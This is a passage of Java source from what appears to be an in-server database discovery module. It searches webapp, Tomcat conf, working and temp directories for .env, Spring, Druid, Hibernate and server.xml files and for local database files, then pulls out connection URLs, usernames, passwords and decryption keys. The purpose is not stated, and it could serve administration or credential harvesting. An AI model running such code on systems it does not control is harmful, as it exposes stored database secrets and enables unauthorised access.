                        String fsPath = extractPathFromUrl(u);
                        if (!roots.isEmpty()) {
                            if (fsPath.length() == 0 || !isPathUnderRoots(fsPath, roots)) {
                                continue;
                            }
                        }
                        scannedCount[0]++;
                        String content = readStreamBounded(u.openStream(), MAX_CONFIG_FILE_BYTES);
                        if (content.length() == 0) continue;
                        String detail = fsPath.length() > 0 ? fsPath : ("classpath:" + resName);
                        parseConfigContent(resName, content, "framework_config", detail, candidates, decryptCtx);
                    }
                } catch (Throwable ignored) {}
            }
        }
    }

    private static void inspectFilesystem(List roots, List webappDirs, int maxFiles, int maxVisited, int[] scannedCount, int[] visitedCount, List candidates, Map decryptCtx, List warnings) {
        List scanRoots = new ArrayList();
        if (!roots.isEmpty()) {
            for (int i = 0; i < roots.size(); i++) {
                File f = new File((String) roots.get(i));
                if (f.exists()) {
                    scanRoots.add(f);
                }
            }
        } else {
            for (int i = 0; i < webappDirs.size(); i++) {
                scanRoots.add(webappDirs.get(i));
            }
            String cwd = System.getProperty("user.dir", "");
            if (cwd.length() > 0) {
                addUniqueDir(scanRoots, new File(cwd));
            }
            String catBase = System.getProperty("catalina.base", "");
            if (catBase.length() > 0) {
                addUniqueDir(scanRoots, new File(catBase, "conf"));
            }
            String tmpDir = System.getProperty("java.io.tmpdir", "");
            if (tmpDir.length() > 0) {
                File tf = new File(tmpDir);
                if (tf.isDirectory()) {
                    scanLocalDbFilesShallow(tf, candidates, maxFiles, maxVisited, visitedCount);
                }
            }
        }

        Map visitedDirs = new HashMap();
        for (int i = 0; i < scanRoots.size() && scannedCount[0] < maxFiles && visitedCount[0] < maxVisited; i++) {
            File root = (File) scanRoots.get(i);
            walkFsBounded(root, 0, maxFiles, maxVisited, scannedCount, visitedCount, visitedDirs, candidates, decryptCtx);
        }
    }

    private static void scanLocalDbFilesShallow(File dir, List candidates, int maxFiles, int maxVisited, int[] visitedCount) {
        File[] files = dir.listFiles();
        if (files == null) return;
        int checked = 0;
        for (int i = 0; i < files.length && checked < maxFiles && visitedCount[0] < maxVisited && candidates.size() < MAX_CANDIDATES; i++) {
            visitedCount[0]++;
            File f = files[i];
            if (f == null || !f.isFile()) {
                continue;
            }
            String low = f.getName().toLowerCase(Locale.ENGLISH);
            if (!isLocalDbFilename(low)) {
                continue;
            }
            checked++;
            maybeAddLocalDbFile(f, candidates);
        }
    }

    private static void walkFsBounded(File node, int depth, int maxFiles, int maxVisited, int[] scannedCount, int[] visitedCount, Map visitedDirs, List candidates, Map decryptCtx) {
        if (node == null || !node.exists() || scannedCount[0] >= maxFiles || visitedCount[0] >= maxVisited || candidates.size() >= MAX_CANDIDATES) {
            return;
        }
        visitedCount[0]++;
        if (node.isFile()) {
            inspectSingleFile(node, scannedCount, candidates, decryptCtx);
            return;
        }
        if (!node.isDirectory() || depth > MAX_SCAN_DEPTH) {
            return;
        }
        String cp = canonicalPath(node);
        if (visitedDirs.containsKey(cp)) {
            return;
        }
        visitedDirs.put(cp, Boolean.TRUE);
        String dName = node.getName().toLowerCase(Locale.ENGLISH);
        if (depth > 0 && (".git".equals(dName) || "node_modules".equals(dName) || "logs".equals(dName)
            || "work".equals(dName) || "temp".equals(dName) || ".idea".equals(dName) || "lib".equals(dName))) {
            return;
        }
        File[] children = node.listFiles();
        if (children == null) return;
        for (int i = 0; i < children.length && scannedCount[0] < maxFiles && visitedCount[0] < maxVisited && candidates.size() < MAX_CANDIDATES; i++) {
            File ch = children[i];
            if (ch == null) continue;
            if (ch.isFile()) {
                visitedCount[0]++;
                inspectSingleFile(ch, scannedCount, candidates, decryptCtx);
            } else if (ch.isDirectory() && depth < MAX_SCAN_DEPTH) {
                walkFsBounded(ch, depth + 1, maxFiles, maxVisited, scannedCount, visitedCount, visitedDirs, candidates, decryptCtx);
            } else {
                visitedCount[0]++;
            }
        }
    }

    private static void inspectSingleFile(File f, int[] scannedCount, List candidates, Map decryptCtx) {
        String name = f.getName();
        String low = name.toLowerCase(Locale.ENGLISH);
        if (isLocalDbFilename(low)) {
            maybeAddLocalDbFile(f, candidates);
            return;
        }
        if (!isCandidateConfigFile(low)) {
            return;
        }
        if (f.length() <= 0 || f.length() > MAX_CONFIG_FILE_BYTES) {
            return;
        }
        scannedCount[0]++;
        try {
            String content = readStreamBounded(new FileInputStream(f), MAX_CONFIG_FILE_BYTES);
            if (content.length() == 0) return;
            String cp = canonicalPath(f);
            String st = (low.startsWith("application") || low.startsWith("bootstrap")
                || low.indexOf("hibernate") >= 0 || low.indexOf("persistence") >= 0
                || low.indexOf("mybatis") >= 0 || low.equals("context.xml"))
                ? "framework_config" : "config_file";
            parseConfigContent(name, content, st, cp, candidates, decryptCtx);
        } catch (Throwable ignored) {}
    }

    private static boolean isCandidateConfigFile(String low) {
        if (low.equals(".env") || low.startsWith(".env.")) return true;
        if (low.equals("application.properties") || low.equals("application.yml") || low.equals("application.yaml")) return true;
        if ((low.startsWith("application-") || low.startsWith("bootstrap"))
            && (low.endsWith(".properties") || low.endsWith(".yml") || low.endsWith(".yaml"))) return true;
        if (low.equals("db.properties") || low.equals("jdbc.properties") || low.equals("druid.properties")
            || low.equals("database.properties") || low.equals("datasource.properties")) return true;
        if (low.equals("hibernate.cfg.xml") || low.equals("persistence.xml") || low.equals("mybatis-config.xml")
            || low.equals("context.xml") || low.equals("server.xml") || low.equals("applicationcontext.xml")) return true;
        return false;
    }

    private static boolean isLocalDbFilename(String low) {
        return low.endsWith(".sqlite") || low.endsWith(".sqlite3") || low.endsWith(".db")
            || low.endsWith(".mv.db") || low.endsWith(".h2.db") || low.endsWith(".script");
    }

    private static void maybeAddLocalDbFile(File f, List candidates) {
        String cp = canonicalPath(f);
        String low = f.getName().toLowerCase(Locale.ENGLISH);
        if (low.endsWith(".mv.db")) {
            String base = cp.substring(0, cp.length() - 6);
            Map cand = newCandidate("local_db_file", cp, "high");
            cand.put("engine", "generic");
            cand.put("name_hint", f.getName());
            cand.put("path", cp);
            cand.put("url", "jdbc:h2:file:" + base);
            cand.put("driver_class", "org.h2.Driver");
            candidates.add(cand);
            return;
        }
        if (low.endsWith(".h2.db")) {
            String base = cp.substring(0, cp.length() - 6);
            Map cand = newCandidate("local_db_file", cp, "high");
            cand.put("engine", "generic");
            cand.put("name_hint", f.getName());
            cand.put("path", cp);
            cand.put("url", "jdbc:h2:file:" + base);
            cand.put("driver_class", "org.h2.Driver");
            candidates.add(cand);
            return;
        }
        if (low.endsWith(".script")) {
            File propsSibling = new File(cp.substring(0, cp.length() - 7) + ".properties");
            if (!propsSibling.isFile()) return;
            String base = cp.substring(0, cp.length() - 7);
            Map cand = newCandidate("local_db_file", cp, "medium");
            cand.put("engine", "generic");
            cand.put("name_hint", f.getName());
            cand.put("path", cp);
            cand.put("url", "jdbc:hsqldb:file:" + base);
            cand.put("driver_class", "org.hsqldb.jdbc.JDBCDriver");
            candidates.add(cand);
            return;
        }
        if (!checkSqliteHeader(f)) {
            return;
        }
        Map cand = newCandidate("local_db_file", cp, "high");
        cand.put("engine", "sqlite");
        cand.put("name_hint", f.getName());
        cand.put("path", cp);
        cand.put("url", "jdbc:sqlite:" + cp);
        cand.put("driver_class", "org.sqlite.JDBC");
        candidates.add(cand);
    }

    private static boolean checkSqliteHeader(File f) {
        if (f == null || !f.isFile() || f.length() < 18L) return false;
        FileInputStream fis = null;
        try {
            fis = new FileInputStream(f);
            byte[] buf = new byte[18];
            int off = 0;
            while (off < 18) {
                int n = fis.read(buf, off, 18 - off);
                if (n <= 0) return false;
                off += n;
            }
            String hdr = new String(buf, 0, 15, "US-ASCII");
            if (!"SQLite format 3".equals(hdr) || buf[15] != 0) {
                return false;
            }
            int pageSize = ((buf[16] & 0xFF) << 8) | (buf[17] & 0xFF);
            return pageSize == 1 || (pageSize >= 512 && (pageSize & (pageSize - 1)) == 0);
        } catch (Throwable ignored) {
            return false;
        } finally {
            quietCloseStream(fis);
        }
    }

    // ==================== Config Parsers (.properties / .env / .yml / .xml) ====================

    private static void parseConfigContent(String filename, String content, String sourceType, String detail, List candidates, Map decryptCtx) {
        String low = filename.toLowerCase(Locale.ENGLISH);
        if (low.endsWith(".xml")) {
            parseXmlConfig(content, sourceType, detail, candidates, decryptCtx);
        } else if (low.endsWith(".yml") || low.endsWith(".yaml")) {
            Map flat = parseYamlFlat(content);
            extractCandidatesFromFlatProperties(flat, sourceType, detail, "high", candidates, decryptCtx);
        } else if (low.equals(".env") || low.startsWith(".env.")) {
            Map kv = parseKeyValueLines(content, true);
            for (Iterator it = kv.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                harvestDecryptPropPair(strVal(e.getKey()), strVal(e.getValue()), decryptCtx);
            }
            extractCandidatesFromEnvMap(kv, sourceType, detail, "high", candidates);
            extractCandidatesFromFlatProperties(kv, sourceType, detail, "high", candidates, decryptCtx);
        } else {
            Map kv = parseKeyValueLines(content, false);
            extractCandidatesFromFlatProperties(kv, sourceType, detail, "high", candidates, decryptCtx);
            extractCandidatesFromEnvMap(kv, sourceType, detail, "medium", candidates);
        }
    }

    private static Map parseKeyValueLines(String content, boolean stripExport) {
        Map out = new LinkedHashMap();
        String[] lines = content.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0 || line.startsWith("#") || line.startsWith("!")) continue;
            if (stripExport && line.startsWith("export ")) {
                line = line.substring(7).trim();
            }
            int eq = line.indexOf('=');
            int col = stripExport ? -1 : line.indexOf(':');
            int sep = eq;
            if (col > 0 && (sep < 0 || col < sep)) {
                sep = col;
            }
            if (sep <= 0) continue;
            String k = line.substring(0, sep).trim();
            String v = unquoteScalar(line.substring(sep + 1).trim());
            if (k.length() > 0 && v.length() > 0) {
                out.put(k, v);
            }
        }
        return out;
    }

    private static Map parseYamlFlat(String content) {
        Map out = new LinkedHashMap();
        List keyStack = new ArrayList();
        List indentStack = new ArrayList();
        String[] lines = content.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String raw = lines[i];
            if (raw.trim().length() == 0 || raw.trim().startsWith("#") || raw.trim().equals("---")) continue;
            int indent = 0;
            while (indent < raw.length() && raw.charAt(indent) == ' ') {
                indent++;
            }
            String trimmed = raw.substring(indent);
            if (trimmed.startsWith("- ")) {
                trimmed = trimmed.substring(2).trim();
                indent += 2;
            }
            int colon = findYamlKeyColon(trimmed);
            if (colon <= 0) continue;
            String key = trimmed.substring(0, colon).trim();
            key = unquoteScalar(key);
            String val = trimmed.substring(colon + 1).trim();
            val = stripYamlInlineComment(val);
            val = unquoteScalar(val);

            while (!indentStack.isEmpty() && ((Integer) indentStack.get(indentStack.size() - 1)).intValue() >= indent) {
                indentStack.remove(indentStack.size() - 1);
                keyStack.remove(keyStack.size() - 1);
            }
            if (val.length() == 0 || val.equals("|") || val.equals(">")) {
                indentStack.add(new Integer(indent));
                keyStack.add(key);
            } else {
                StringBuilder full = new StringBuilder();
                for (int s = 0; s < keyStack.size(); s++) {
                    if (full.length() > 0) full.append('.');
                    full.append(keyStack.get(s));
                }
                if (full.length() > 0) full.append('.');
                full.append(key);
                out.put(full.toString(), val);
            }
        }
        return out;
    }

    private static int findYamlKeyColon(String s) {
        boolean inS = false;
        boolean inD = false;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '\'' && !inD) inS = !inS;
            else if (c == '"' && !inS) inD = !inD;
            else if (c == ':' && !inS && !inD) {
                if (i + 1 == s.length() || s.charAt(i + 1) == ' ' || s.charAt(i + 1) == '\t') {
                    return i;
                }
            }
        }
        return -1;
    }

    private static String stripYamlInlineComment(String s) {
        boolean inS = false;
        boolean inD = false;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '\'' && !inD) inS = !inS;
            else if (c == '"' && !inS) inD = !inD;
            else if (c == '#' && !inS && !inD && (i == 0 || s.charAt(i - 1) == ' ' || s.charAt(i - 1) == '\t')) {
                return s.substring(0, i).trim();
            }
        }
        return s.trim();
    }

    private static String unquoteScalar(String s) {
        if (s == null) return "";
        s = s.trim();
        if (s.length() >= 2) {
            if ((s.startsWith("\"") && s.endsWith("\"")) || (s.startsWith("'") && s.endsWith("'"))) {
                return s.substring(1, s.length() - 1);
            }
        }
        return s;
    }

    private static void extractCandidatesFromFlatProperties(Map props, String sourceType, String detail, String conf, List candidates, Map decryptCtx) {
        if (props == null || props.isEmpty()) return;
        Map groups = new LinkedHashMap();

        for (Iterator it = props.entrySet().iterator(); it.hasNext();) {
            Map.Entry e = (Map.Entry) it.next();
            String rawKey = strVal(e.getKey()).trim();
            String val = strVal(e.getValue()).trim();
            if (rawKey.length() == 0 || val.length() == 0) continue;
            // Ignore unresolved Spring placeholder-only values without default
            if (val.startsWith("${") && val.endsWith("}") && val.indexOf(':') < 0) {
                continue;
            }
            if (val.startsWith("${") && val.endsWith("}") && val.indexOf(':') > 0) {
                val = val.substring(val.indexOf(':') + 1, val.length() - 1);
            }
            harvestDecryptPropPair(rawKey, val, decryptCtx);

            String low = rawKey.toLowerCase(Locale.ENGLISH);
            String field = normalizeDottedField(low);
            if (field == null) {
                if (looksLikeDbUrl(val)) {
                    Map cand = newCandidate(sourceType, detail + "#" + rawKey, conf);
                    cand.put("name_hint", rawKey);
                    cand.put("url", val);
                    candidates.add(cand);
                }
                continue;
            }
            String prefix = extractDottedPrefix(low);
            Map g = (Map) groups.get(prefix);
            if (g == null) {
                g = new LinkedHashMap();
                groups.put(prefix, g);
            }
            if (!g.containsKey(field)) {
                g.put(field, val);
            }
        }

        for (Iterator it = groups.entrySet().iterator(); it.hasNext();) {
            Map.Entry e = (Map.Entry) it.next();
            String prefix = (String) e.getKey();
            Map g = (Map) e.getValue();
            String url = strVal(g.get("url"));
            String host = strVal(g.get("host"));
            String db = strVal(g.get("database"));
            String user = strVal(g.get("username"));
            String pass = strVal(g.get("password"));
            String driver = strVal(g.get("driver"));
            String portStr = strVal(g.get("port"));
            String schema = strVal(g.get("schema"));
            String connProps = strVal(g.get("connection_properties"));
            String pubKey = strVal(g.get("public_key"));

            if (url.length() == 0 && host.length() == 0) continue;
            if (url.length() > 0 && !looksLikeDbUrl(url) && driver.length() == 0) continue;

            Map cand = newCandidate(sourceType, prefix.length() > 0 ? (detail + "#" + prefix) : detail, conf);
            cand.put("name_hint", prefix.length() > 0 ? prefix : detail);
            if (url.length() > 0) cand.put("url", url);
            if (host.length() > 0) cand.put("host", host);
            int port = parsePort(portStr);
            if (port > 0) cand.put("port", new Integer(port));
            if (db.length() > 0) cand.put("database", db);
            if (schema.length() > 0) cand.put("schema", schema);
            if (user.length() > 0) cand.put("username", user);
            if (pass.length() > 0) cand.put("password", pass);
            if (driver.length() > 0) cand.put("driver_class", driver);
            Map extraProps = (Map) cand.get("properties");
            if (connProps.length() > 0) {
                parseSemicolonPropsInto(connProps, extraProps);
            }
            if (pubKey.length() > 0) {
                extraProps.put("config.decrypt.key", pubKey);
            }
            candidates.add(cand);
        }
    }

    private static String normalizeDottedField(String lowKey) {
        int dot = lowKey.lastIndexOf('.');
        String leaf = dot >= 0 ? lowKey.substring(dot + 1) : lowKey;
        String cleanLeaf = leaf.replace("-", "").replace("_", "");
        boolean hasDbContext = lowKey.indexOf("datasource") >= 0 || lowKey.indexOf("jdbc") >= 0
            || lowKey.indexOf("druid") >= 0 || lowKey.indexOf("hikari") >= 0
            || lowKey.indexOf("hibernate.connection") >= 0 || lowKey.indexOf("database") >= 0
            || lowKey.startsWith("db.") || lowKey.indexOf(".db.") >= 0 || dot < 0;
        if (!hasDbContext) return null;

        if ("url".equals(cleanLeaf) || "jdbcurl".equals(cleanLeaf) || "connectionurl".equals(cleanLeaf)) return "url";
        if ("username".equals(cleanLeaf) || "user".equals(cleanLeaf)) return "username";
        if ("password".equals(cleanLeaf) || "pass".equals(cleanLeaf)) return "password";
        if ("driverclassname".equals(cleanLeaf) || "driverclass".equals(cleanLeaf) || "driver".equals(cleanLeaf)) return "driver";
        if ("host".equals(cleanLeaf) || "hostname".equals(cleanLeaf) || "servername".equals(cleanLeaf)) return "host";
        if ("port".equals(cleanLeaf) || "portnumber".equals(cleanLeaf)) return "port";
        if ("database".equals(cleanLeaf) || "dbname".equals(cleanLeaf) || "databasename".equals(cleanLeaf)) return "database";
        if ("schema".equals(cleanLeaf)) return "schema";
        if ("connectionproperties".equals(cleanLeaf) || "connectproperties".equals(cleanLeaf)) return "connection_properties";
        if ("publickey".equals(cleanLeaf)) return "public_key";
        return null;
    }

    private static String extractDottedPrefix(String lowKey) {
        int dot = lowKey.lastIndexOf('.');
        return dot > 0 ? lowKey.substring(0, dot) : "";
    }

    private static boolean isDbRelatedPropKey(String key) {
        String low = key.toLowerCase(Locale.ENGLISH);
        return low.indexOf("datasource") >= 0 || low.indexOf("jdbc") >= 0 || low.indexOf("druid") >= 0
            || low.indexOf("hikari") >= 0 || low.indexOf("hibernate.connection") >= 0 || low.indexOf("database") >= 0;
    }

    private static void parseXmlConfig(String content, String sourceType, String detail, List candidates, Map decryptCtx) {
        // 1. <Resource ... url="..." username="..." password="..." driverClassName="..." />
        Matcher rm = XML_RESOURCE_PAT.matcher(content);
        while (rm.find()) {
            String attrsStr = rm.group(1);
            Map attrs = parseXmlAttrs(attrsStr);
            String url = firstMapStrIgnoreCase(attrs, new String[]{"url", "jdbcUrl", "connectionURL"});
            if (url.length() == 0) continue;
            Map cand = newCandidate(sourceType, detail + "#Resource:" + firstMapStrIgnoreCase(attrs, new String[]{"name"}), "high");
            cand.put("name_hint", firstMapStrIgnoreCase(attrs, new String[]{"name"}));
            cand.put("url", url);
            String user = firstMapStrIgnoreCase(attrs, new String[]{"username", "user"});
            String pass = firstMapStrIgnoreCase(attrs, new String[]{"password"});
            String drv = firstMapStrIgnoreCase(attrs, new String[]{"driverClassName", "driverClass"});
            if (user.length() > 0) cand.put("username", user);
            if (pass.length() > 0) cand.put("password", pass);
            if (drv.length() > 0) cand.put("driver_class", drv);
            candidates.add(cand);
        }

        // 2. <property name="..." value="..."/> or <property name="...">value</property>
        Map xmlProps = new LinkedHashMap();
        Matcher pm = XML_PROP_TAG_PAT.matcher(content);
        while (pm.find()) {
            Map attrs = parseXmlAttrs(pm.group(1));
            String name = firstMapStrIgnoreCase(attrs, new String[]{"name"});
            String val = firstMapStrIgnoreCase(attrs, new String[]{"value"});
            if (val.length() == 0 && pm.group(2) != null) {
                val = pm.group(2).trim();
            }
            if (name.length() > 0 && val.length() > 0) {
                xmlProps.put(name, val);
            }
        }
        if (!xmlProps.isEmpty()) {
            extractCandidatesFromFlatProperties(xmlProps, sourceType, detail, "high", candidates, decryptCtx);
        }
    }

    private static Map parseXmlAttrs(String s) {
        Map out = new LinkedHashMap();
        if (s == null) return out;
        Matcher m = XML_ATTR_PAT.matcher(s);
        while (m.find()) {
            String k = m.group(1);
            String v = m.group(2) != null ? m.group(2) : m.group(3);
            if (k != null && v != null) {
                out.put(k, v);
            }
        }
        return out;
    }

    // ==================== Embedded Driver Fallbacks ====================

    private static void emitEmbeddedDriverFallbacks(List availableDrivers, List candidates) {
        boolean hasH2 = false;
        boolean hasHsql = false;
        boolean hasDerby = false;
        boolean hasSqlite = false;
        for (int i = 0; i < candidates.size(); i++) {
            Map c = (Map) candidates.get(i);
            String u = strVal(c.get("url")).toLowerCase(Locale.ENGLISH);
            String d = strVal(c.get("driver_class")).toLowerCase(Locale.ENGLISH);
            String eng = strVal(c.get("engine")).toLowerCase(Locale.ENGLISH);
            if (u.indexOf("jdbc:h2:") >= 0 || d.indexOf("org.h2.") >= 0) hasH2 = true;
            if (u.indexOf("jdbc:hsqldb:") >= 0 || d.indexOf("hsqldb") >= 0) hasHsql = true;
            if (u.indexOf("jdbc:derby:") >= 0 || d.indexOf("derby") >= 0) hasDerby = true;
            if (u.indexOf("jdbc:sqlite:") >= 0 || d.indexOf("sqlite") >= 0 || "sqlite".equals(eng)) hasSqlite = true;
        }

        for (int i = 0; i < availableDrivers.size(); i++) {
            Map drv = (Map) availableDrivers.get(i);
            String dc = strVal(drv.get("driver_class"));
            String jp = strVal(drv.get("jar_path"));
            if ("org.h2.Driver".equals(dc) && !hasH2) {
                hasH2 = true;
                Map c = newCandidate("local_db_file", "classpath:" + dc, "low");
                c.put("engine", "generic");
                c.put("name_hint", "H2 Embedded (testdb)");
                c.put("url", "jdbc:h2:mem:testdb;DB_CLOSE_DELAY=-1");
                c.put("username", "sa");
                c.put("password", "");
                c.put("driver_class", dc);
                if (jp.length() > 0) c.put("driver_libs", singletonList(jp));
                candidates.add(c);
            } else if (("org.hsqldb.jdbc.JDBCDriver".equals(dc) || "org.hsqldb.jdbcDriver".equals(dc)) && !hasHsql) {
                hasHsql = true;
                Map c = newCandidate("local_db_file", "classpath:" + dc, "low");
                c.put("engine", "generic");
                c.put("name_hint", "HSQLDB Embedded (testdb)");
                c.put("url", "jdbc:hsqldb:mem:testdb");
                c.put("username", "SA");
                c.put("password", "");
                c.put("driver_class", dc);
                if (jp.length() > 0) c.put("driver_libs", singletonList(jp));
                candidates.add(c);
            } else if ("org.apache.derby.jdbc.EmbeddedDriver".equals(dc) && !hasDerby) {
                hasDerby = true;
                Map c = newCandidate("local_db_file", "classpath:" + dc, "low");
                c.put("engine", "generic");
                c.put("name_hint", "Apache Derby Embedded (testdb)");
                c.put("url", "jdbc:derby:memory:testdb;create=true");
                c.put("driver_class", dc);
                if (jp.length() > 0) c.put("driver_libs", singletonList(jp));
                candidates.add(c);
            } else if ("org.sqlite.JDBC".equals(dc) && !hasSqlite) {
                hasSqlite = true;
                Map c = newCandidate("local_db_file", "classpath:" + dc, "low");
                c.put("engine", "sqlite");
                c.put("name_hint", "SQLite In-Memory");
                c.put("url", "jdbc:sqlite::memory:");
                c.put("driver_class", dc);
                if (jp.length() > 0) c.put("driver_libs", singletonList(jp));
                candidates.add(c);
            }
        }
    }

    // ==================== Candidate Enrichment, Filtering & URL Parsing ====================

    private static List finalizeCandidates(List raw, List availableDrivers, Map driverJarByClass, List roots) {
        List out = new ArrayList();
        Map seenKeys = new HashMap();
        for (int i = 0; i < raw.size() && out.size() < MAX_CANDIDATES; i++) {
            Map c = (Map) raw.get(i);
            enrichCandidateFromUrl(c);
            attachDriverInfo(c, availableDrivers, driverJarByClass);

            if (!roots.isEmpty()) {
                String p = strVal(c.get("path"));
                if (p.length() > 0 && !isPathUnderRoots(p, roots)) {
                    continue;
                }
                String st = strVal(c.get("source_type"));
                if ("local_db_file".equals(st) || "config_file".equals(st)) {
                    String sd = strVal(c.get("source_detail"));
                    int hash = sd.indexOf('#');
                    String filePart = hash > 0 ? sd.substring(0, hash) : sd;
                    if (!isPathUnderRoots(filePart, roots)) {
                        continue;
                    }
                }
            }

            String beanKey = "";
            Object locObj = c.get("pool_locator");
            if (locObj instanceof Map) {
                beanKey = "|" + strVal(((Map) locObj).get("bean_name")) + "|" + strVal(((Map) locObj).get("identity_hash"));
            }
            String dedup = strVal(c.get("engine")) + "|" + strVal(c.get("url")) + "|" + strVal(c.get("host"))
                + "|" + strVal(c.get("port")) + "|" + strVal(c.get("database")) + "|" + strVal(c.get("path"))
                + "|" + strVal(c.get("username")) + "|" + strVal(c.get("source_type")) + beanKey;
            if (seenKeys.containsKey(dedup)) {
                continue;
            }
            seenKeys.put(dedup, Boolean.TRUE);
            out.add(c);
        }
        return out;
    }

    private static void enrichCandidateFromUrl(Map c) {
        String url = strVal(c.get("url"));
        String eng = strVal(c.get("engine"));
        String drv = strVal(c.get("driver_class"));

        if (eng.length() == 0 && drv.length() > 0) {
            eng = inferEngineFromDriver(drv);
        }
        if (url.length() > 0) {
            String low = url.toLowerCase(Locale.ENGLISH);
            if (low.startsWith("jdbc:mariadb:")) {
                eng = "mariadb";
            } else if (low.startsWith("jdbc:mysql:")) {
                eng = "mysql";
            } else if (low.startsWith("jdbc:postgresql:")) {
                eng = "postgresql";
            } else if (low.startsWith("jdbc:opengauss:")) {
                eng = "opengauss";
            } else if (low.startsWith("jdbc:gaussdb:")) {
                eng = "gaussdb";
            } else if (low.startsWith("jdbc:kingbase")) {
                eng = "kingbase";
            } else if (low.startsWith("jdbc:dm:")) {
                eng = "dm";
            } else if (low.startsWith("jdbc:oracle:")) {
                eng = "oracle";
            } else if (low.startsWith("jdbc:sqlserver:") || low.startsWith("jdbc:jtds:sqlserver:")) {
                eng = "sqlserver";
            } else if (low.startsWith("jdbc:sqlite:")) {
                eng = "sqlite";
                if (strVal(c.get("path")).length() == 0) {
                    String p = url.substring("jdbc:sqlite:".length());
                    int q = p.indexOf('?');
                    if (q >= 0) p = p.substring(0, q);
                    if (p.length() > 0) c.put("path", p);
                }
            } else if (low.startsWith("jdbc:h2:") || low.startsWith("jdbc:hsqldb:") || low.startsWith("jdbc:derby:")) {
                eng = "generic";
            } else if (low.startsWith("mysql://")) {
                eng = "mysql";
            } else if (low.startsWith("mariadb://")) {
                eng = "mariadb";
            } else if (low.startsWith("postgres://") || low.startsWith("postgresql://")) {
                eng = "postgresql";
            } else if (low.startsWith("sqlserver://") || low.startsWith("mssql://")) {
                eng = "sqlserver";
            } else if (low.startsWith("oracle://")) {
                eng = "oracle";
            } else if (low.startsWith("sqlite://")) {
                eng = "sqlite";
            }

            // Extract host:port/database for standard //host:port/db URLs
            int sl = url.indexOf("//");
            if (sl >= 0 && !"sqlite".equals(eng)) {
                String rest = url.substring(sl + 2);
                int q = rest.indexOf('?');
                if (q >= 0) rest = rest.substring(0, q);
                int semi = rest.indexOf(';');
                if (semi >= 0) rest = rest.substring(0, semi);
                int at = rest.indexOf('@');
                if (at > 0) {
                    String userInfo = rest.substring(0, at);
                    rest = rest.substring(at + 1);
                    int col = userInfo.indexOf(':');
                    if (col >= 0) {
                        if (strVal(c.get("username")).length() == 0) c.put("username", urlDecodeSafe(userInfo.substring(0, col)));
                        if (strVal(c.get("password")).length() == 0) c.put("password", urlDecodeSafe(userInfo.substring(col + 1)));
                    } else if (strVal(c.get("username")).length() == 0) {
                        c.put("username", urlDecodeSafe(userInfo));
                    }
                }
                int slash = rest.indexOf('/');
                String hostPort = slash >= 0 ? rest.substring(0, slash) : rest;
                String dbPart = slash >= 0 ? rest.substring(slash + 1) : "";
                int col = hostPort.lastIndexOf(':');
                if (col > 0) {
                    if (strVal(c.get("host")).length() == 0) c.put("host", hostPort.substring(0, col));
                    int p = parsePort(hostPort.substring(col + 1));
                    if (p > 0 && intVal(c.get("port")) <= 0) c.put("port", new Integer(p));
                } else if (hostPort.length() > 0 && strVal(c.get("host")).length() == 0) {
                    c.put("host", hostPort);
                }
                if (dbPart.length() > 0 && strVal(c.get("database")).length() == 0) {
                    c.put("database", dbPart);
                }
            }
        }
        if (eng.length() == 0) eng = "generic";
        c.put("engine", eng);
    }

    private static void attachDriverInfo(Map c, List availableDrivers, Map driverJarByClass) {
        String drv = strVal(c.get("driver_class"));
        String eng = strVal(c.get("engine"));
        String url = strVal(c.get("url")).toLowerCase(Locale.ENGLISH);

        if (drv.length() == 0) {
            if (url.startsWith("jdbc:h2:")) drv = findAvailableDriver(availableDrivers, "org.h2.Driver", "org.h2.Driver");
            else if (url.startsWith("jdbc:hsqldb:")) drv = findAvailableDriver(availableDrivers, "org.hsqldb.jdbc.JDBCDriver", "org.hsqldb.jdbc.JDBCDriver");
            else if (url.startsWith("jdbc:derby:")) drv = findAvailableDriver(availableDrivers, "org.apache.derby.jdbc.EmbeddedDriver", "org.apache.derby.jdbc.EmbeddedDriver");
            else {
                for (int i = 0; i < availableDrivers.size(); i++) {
                    Map ad = (Map) availableDrivers.get(i);
                    if (eng.equals(ad.get("engine_hint"))) {
                        drv = strVal(ad.get("driver_class"));
                        break;
                    }
                }
            }
            if (drv.length() > 0) {
                c.put("driver_class", drv);
            }
        }

        List libs = (List) c.get("driver_libs");
        if ((libs == null || libs.isEmpty()) && drv.length() > 0) {
            String jp = strVal(driverJarByClass.get(drv));
            if (jp.length() > 0) {
                c.put("driver_libs", singletonList(jp));
            }
        }
    }

    private static String findAvailableDriver(List availableDrivers, String preferred, String fallback) {
        for (int i = 0; i < availableDrivers.size(); i++) {
            Map ad = (Map) availableDrivers.get(i);
            if (preferred.equals(ad.get("driver_class"))) return preferred;
        }
        return fallback;
    }

    private static String inferEngineFromDriver(String clsName) {
        String low = clsName.toLowerCase(Locale.ENGLISH);
        if (low.indexOf("mariadb") >= 0) return "mariadb";
        if (low.indexOf("mysql") >= 0) return "mysql";
        if (low.indexOf("opengauss") >= 0) return "opengauss";
        if (low.indexOf("gauss") >= 0) return "gaussdb";
        if (low.indexOf("kingbase") >= 0) return "kingbase";
        if (low.indexOf("postgresql") >= 0) return "postgresql";
        if (low.indexOf("oracle") >= 0) return "oracle";
        if (low.indexOf("sqlserver") >= 0 || low.indexOf("jtds") >= 0) return "sqlserver";
        if (low.indexOf("sqlite") >= 0) return "sqlite";
        if (low.startsWith("dm.jdbc")) return "dm";
        return "generic";
    }

    private static boolean looksLikeDbUrl(String v) {
        String low = v.toLowerCase(Locale.ENGLISH);
        return low.startsWith("jdbc:") || low.startsWith("mysql://") || low.startsWith("mariadb://")
            || low.startsWith("postgres://") || low.startsWith("postgresql://")
            || low.startsWith("oracle://") || low.startsWith("sqlserver://")
            || low.startsWith("mssql://") || low.startsWith("sqlite://");
    }

    // ==================== Reflection & Utility Helpers ====================

    private static Map newCandidate(String sourceType, String sourceDetail, String confidence) {
        Map m = new LinkedHashMap();
        m.put("source_type", sourceType);
        m.put("source_detail", sourceDetail != null ? sourceDetail : "");
        m.put("confidence", confidence);
        m.put("engine", "");
        m.put("name_hint", "");
        m.put("host", "");
        m.put("port", new Integer(0));
        m.put("database", "");
        m.put("schema", "");
        m.put("path", "");
        m.put("username", "");
        m.put("password", "");
